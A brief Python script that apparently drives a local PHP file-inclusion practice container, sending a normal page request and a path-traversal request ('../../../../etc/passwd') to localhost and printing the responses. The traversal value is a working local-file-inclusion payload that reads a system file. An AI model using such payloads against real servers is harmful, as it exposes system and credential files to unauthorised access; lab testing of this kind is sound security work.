"""HTTP helper for the PHP LFI/RFI container; start docker compose first."""
import requests
BASE='http://127.0.0.1:8017/index.php'
if __name__=='__main__':
    for page in ['pages/home.php','../../../../etc/passwd']:
        r=requests.get(BASE,params={'page':page},timeout=5)
        print(f'{r.status_code} {r.url}\n{r.text[:200]}')
